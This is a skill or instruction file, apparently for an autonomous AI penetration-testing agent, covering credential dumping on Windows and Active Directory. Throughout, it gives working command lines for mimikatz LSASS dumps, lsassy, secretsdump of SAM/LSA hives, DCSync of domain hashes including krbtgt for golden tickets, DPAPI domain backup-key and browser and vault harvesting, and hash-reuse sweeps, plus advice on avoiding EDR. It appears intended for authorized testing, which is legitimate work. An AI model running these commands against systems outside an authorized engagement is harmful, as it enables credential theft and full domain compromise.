---
name: credential-dumping
description: "Invoke skill once a shell, admin share, or domain credential is in hand: harvest secrets from LSASS, SAM/LSA/DPAPI, browser and vault stores, and DCSync the domain — secretsdump, mimikatz, pypykatz, lsassy, donpapi, dpapi. Turns one foothold into the next credential."
---

# Credential dumping

Exploitation / Privilege Escalation, credential access. Companion `local-privesc`, `active-directory`, `payload-c2`. A shell is a foothold; a credential is reach. Standing finding quality gates apply — a dump is only a finding once a hash or plaintext is shown to authenticate somewhere.

## Boundaries

- Dumping is read-mostly but not free: LSASS read can trip EDR, DCSync hits the DC. One pass, then parse offline.
- Never crack on the target. Pull the hash out, crack on the worker or the panel.
- Record the exact command, the source (host, hive, PID), and the account the dump ran as in the fact. A hash with no provenance is unusable later.
- Worker rootfs is read-only: stage every dump under `/tmp` or `/home/exec`, and pull it out before the task ends.
- `mimikatz.exe` and `mimikatz32.exe` are Windows PEs staged in the image — upload them, never expect to run them on the worker.

## Phase 1: pick the source before the tool

| Position | Source | Tool |
| --- | --- | --- |
| Local admin on Windows host | LSASS memory | `mimikatz sekurlsa::logonpasswords`, `lsassy` |
| Local admin, LSASS locked | SAM + LSA + SECURITY hives | `secretsdump -sam -security -system` |
| Domain admin / DCSync right | `DRSUAPI` on the DC | `secretsdump -just-dc-ntlm` |
| User context, no admin | DPAPI blobs, browser stores, vaults | `dpapi`, `dpapidump`, `donpapi` |
| Offline hive or minidump already pulled | file on disk | `pypykatz lsa minidump`, `pypykatz registry` |

No admin and no DPAPI context → go back to `local-privesc` first. Dumping without the right token returns empty and burns the window.

## Phase 2: LSASS

```bash
# remote, credentialed, no agent on the box
lsassy -d DOMAIN -u USER -p PASS HOST
lsassy -d DOMAIN -u USER -H NTHASH HOST --method comsvcs
```

```powershell
# on the box, admin shell
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "sekurlsa::ekeys" exit
.\mimikatz.exe "privilege::debug" "sekurlsa::dpapi" exit
```

- `sekurlsa::logonpasswords` gives NTLM + sometimes plaintext for interactive sessions. `sekurlsa::ekeys` gives AES keys — prefer AES for later `psexec`/`wmiexec` where NTLM is blocked.
- `lsassy` uses comsvcs/`procdump`/`nanodump` remotely and parses in one step. `procdump`/`nanodump` are Windows-side binaries, not in the worker image — lsassy ships its own dump method, so it works without them. If it returns nothing, LSASS is protected (Credential Guard, PPL) — fall through to hives.
- Minidump already on disk: `pypykatz lsa minidump lsass.dmp`. `pypykatz` is the offline parser; it never touches the target.

## Phase 3: registry hives

```bash
secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL
secretsdump DOMAIN/USER:PASS@HOST -just-dc-ntlm
secretsdump -hashes :NTHASH DOMAIN/USER@HOST -just-dc-user krbtgt
```

- Local hives give local accounts, LSA secrets, cached domain credentials (`$DCC2`), service account passwords, and machine account keys.
- `-just-dc-ntlm` is the DCSync path: needs Replicating Directory Changes on the domain. `-just-dc-user krbtgt` is the golden-ticket prerequisite — grab it once and note it.
- `-pwd-last-set` and `-user-status` make the output triageable; run them so the report can rank stale and disabled accounts.

## Phase 4: DPAPI and user stores

```bash
dpapi.py masterkeys -file MASTERKEY -sid S-1-5-21-... -password USERPASS
dpapi.py backupkeys -t DOMAIN/USER:PASS@DC
dpapidump.py -d DOMAIN -u USER -p PASS HOST
donpapi collect -d DOMAIN -u USER -p PASS --target HOST
```

- DPAPI master keys decrypt browser logins, RDP saved creds, Wi-Fi, and app secrets. Domain backup key (`backupkeys`) decrypts every user's master keys at once — highest value, needs DA.
- `donpapi` walks the user profile and pulls browser/credential-manager/vault stores in one pass. It is loud; scope it to the hosts that matter.
- Decrypted blobs are plaintext credentials: record them as facts immediately, they are the finding.

## Phase 5: triage and hand off

- Rank by reach: DA/EA > service account with delegation > local admin reuse > stale user. Crack only what unlocks the next hop.
- Reuse check before cracking: `nxc smb CIDR -u USER -H HASH` finds where the hash already works. A reused local-admin hash is lateral movement, not a crack job.
- Hand domain material to `active-directory` (Kerberoast, delegation, ADCS). Hand local admin to `local-privesc` for the next host.
- `record_capability` each credential with host, account, and type so the planner stops re-dumping the same box.

## Tools

`secretsdump`, `mimikatz.exe`, `mimikatz32.exe`, `lsassy`, `pypykatz`, `donpapi`, `dpapi`, `dpapidump`, `regsecrets`, `nxc`, `hashcat` (offline crack), `smbclient`/`wmiexec`/`psexec` (reuse). All are in the image; the `.exe` ones are Windows binaries — copy them to the target, they do not run in the worker.

## Completion self-check

- [ ] Source and account recorded for every dump
- [ ] Hash or plaintext shown to authenticate somewhere, not just printed
- [ ] AES keys captured where NTLM is blocked
- [ ] Dump files pulled off the target and out of `/tmp`
- [ ] Credentials recorded as facts with provenance
- [ ] `krbtgt` noted if DCSync succeeded

## Worker checklist (every run)

- [ ] Confirm the token actually has the right (`whoami /priv`, `net localgroup administrators`)
- [ ] Stage dumps under `/tmp` or `/home/exec`, never the read-only rootfs
- [ ] One LSASS pass, then parse offline — do not loop the dump
- [ ] Upload `mimikatz.exe` for x64 targets, `mimikatz32.exe` for x86
- [ ] Pull every dump file out before the task ends
- [ ] Record each credential as a fact with host, account, type

## Penetration testing checklist

- [ ] LSASS dumped or hives pulled, not both blindly
- [ ] LSA secrets and cached domain credentials reviewed
- [ ] DCSync attempted only with the replication right confirmed
- [ ] DPAPI master keys and domain backup key attempted
- [ ] Browser and vault stores harvested on user-context hosts
- [ ] Hash reuse mapped across the scope before cracking
- [ ] Every credential traced to a host and an account in the report
